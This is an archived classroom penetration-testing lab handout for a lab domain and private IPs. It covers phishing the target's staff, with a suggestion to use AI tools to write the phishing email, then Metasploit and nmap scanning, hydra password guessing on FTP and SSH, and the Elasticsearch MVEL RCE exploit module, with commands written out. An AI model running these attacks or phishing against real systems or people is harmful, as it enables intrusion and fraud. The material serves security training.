> **ARCHIVED.** This page is from an earlier class. Some steps are wrong and the lab range it needs is not running. Use the 2027 labs in the sidebar.

# 5 Hour single class version
1. Do your non-technical labs using browser & Google sheet input.
1. Ask questions if you have problems

# Labs for single 5 hour session
## Reconnaissance 
* Capture user information to build user list
* As we go populate artifact sheet https://docs.google.com/spreadsheets/d/1PKUTPte-TtIfNynMUmftrUnH6cjmmXOGzBUqm2UcN6w
## Recon of website expsec.us
* Collect social media or public data
* think of all the ways admins build user logins - populate user list on sheet
* think of all ways to make a bad password, or login use to populate password list
## Social engineer via email
* You need a disposable Gmail account; build one now. ( normall you would need 2 or more)
* You must send separate emails, copy and paste is your friend (normally you would program this)
* Find all email addresses on the expsec website try sending email to see if it is a live account. Use a subject of test expsec
* You should record your reply in the google sheet
* read the reply it has other hints
* Send email craft something that is plausable, look at what their role is in the company. Ask them questions about their job.
* If you have access to Ai interfaces try to craft a phishing email.
## Wait until I turn off the rate limiting rules before continuing.
* Once you have collected passwords, test them as logins for expsec.us
* Once you login with an account test, your ability to do activities on the site like new post or new pages
* Record the specific capabilities of individual accounts in your Google artifact Sheet
## Demonstration of Kali 
* Load user list into Kali with wget https://ceh-v11-20220609.s3.amazonaws.com/expsecusers.txt
* cat expsecusers.txt 
## Load password list into Kali
* https://www.kali.org/tools/seclists/
## Scan, Collect & Document what services are we running on victims?
* Victim IP addresses: 10.0.0.10 & 10.0.0.21 (2)
* Using Metasploit and Nmap together as a scanner

* IN KALI
* 	@ $
* 		bash
* this is an insecure shortcut for production systems
* 		sudo -i
* 	@ root
* 		msfconsole
* 	@ msf6>
* 		db_nmap -sS -A 10.0.0.10-21
* 		services
* Document
* IN Artifact repository Manually (google sheet/ YOUR copy and paste)
* 	Copy output to Vulnerabilities 1 tab (still unconfirmed)
* https://docs.google.com/spreadsheets/d/1PMK589QX5tC9KAMsuoTnR2uVhEVh8830xJNC0N0zdyM/edit?usp=sharing
* 	Reformat
* IN KALI
* 	@ msf6>
* 		exit
* !!!done!!!
### Upload large password lists & expsec possible user list
* IN KALI
* 	@ root
* 		apt -y install seclists
* 		seclists -h
* Upload expsec possible user list & custom password list
* Shortcut: I put cleaned expsec (this takes planning & process)
* User list on AWS S3
* ` Using wget & moving into correct directory
* IN KALI
* 	@ root
* 		wget https://ceh-v11-20220609.s3.amazonaws.com/expsecusers.txt
* 		mv expsecusers.txt /usr/share/seclists/Usernames/
* 		wget https://ceh-v11-20220609.s3.amazonaws.com/expsec-passwords.txt
* 		mv expsec-passwords.txt /usr/share/seclists/Passwords/
* !!!done!!!	
### Password Guessing against 2 targets running FTP & SSH
* Using hydra
* From Scan: Port 21 & 22 are open on .10 & .21
* From seclist we have multiple list (one real short, one fake because the lab can't take 122 hrs)
* make 2 target lists by echoing data into a file
* IN KALI
* 	@ root
* 		echo '10.0.0.10:21' >> targetsFTP.txt
* 		echo '10.0.0.21:21' >> targetsFTP.txt
* 		echo '10.0.0.10:22' >> targetsSSH.txt && echo '10.0.0.21:22' >> targetsSSH.txt	
* verify your file contents
* 		cat targetsFTP.txt
* 		cat targetsSSH.txt
* verify if you are in /usr/share/seclist (see 2 target files above)
* 		ls
* execute password attack
* 		hydra -L ./Usernames/expsecusers.txt  -P ./Passwords/expsec-passwords.txt -M targetsFTP.txt ftp	
* 		hydra -L ./Usernames/expsecusers.txt  -P ./Passwords/expsec-passwords.txt -M targetsSSH.txt ssh		
* Who do we get?
* Document
* IN Artifact repository Manually (google sheet/ your copy and paste)
* 	Copy output to Vulnerabilities 1 tab (still unconfirmed)
* 	Reformat
* !!!done!!!	
### Vulnerability search: for three found
* 	ProFTPD 1.3.5
* 	Oracle Glassfish Application Server
* 	wap-wsp / port 9200
* 	(for last one google: what is wap-wsp / port 9200)
* Research using both:
* 	https://nvd.nist.gov/vuln/search
* 	https://www.exploit-db.com/
* Document
* IN Artifact repository Manually (google sheet/ your copy and paste)
* Pretend you have all three of these in your organization
* Which is worse and why?
* !!!done!!!
### Exploit
* We have SSH so we can do anything. But we are not.
* Start a SSH instance and escalate priv.
* IN KALI
* 	@ root
* 		ssh 10.0.0.21 -l boba_fett
* 	Supply password from your Artifact's sheet
* 		CTRL Z
* You now have a remote shell on the windows victim ( it will NOT act like your Kali terminal)
* What you can do depends on microsoft administrator skills.
* 	
* Exploit port 9200
* IN KALI
* 	@ msf6>
* 	? what services have we captured
* 		services
* 	? use exploit (CVE-2014-3120)
* I am not giving you the settings for set ( you must think and apply what you have learned)
* 		use exploit/multi/elasticsearch/script_mvel_rce
* 		set RHOST
* 		set LHOST
* 		set RPORT
* 		set LPORT 4444
* normally we set PAYLOAD but we are trying to verify exploit only
* 		run
* returned message: Exploit completed, but no session was created.
* !!!done!!!
## Repeat this 300 times and you have a full penetration test.
# SHUT DOWN ALL MACHINES IF YOU WANT TO KEEP PAYING AND RESTART LAB
# DELETE CLOUD FORMATION & DETELE AMI'S TO STOP PAYING
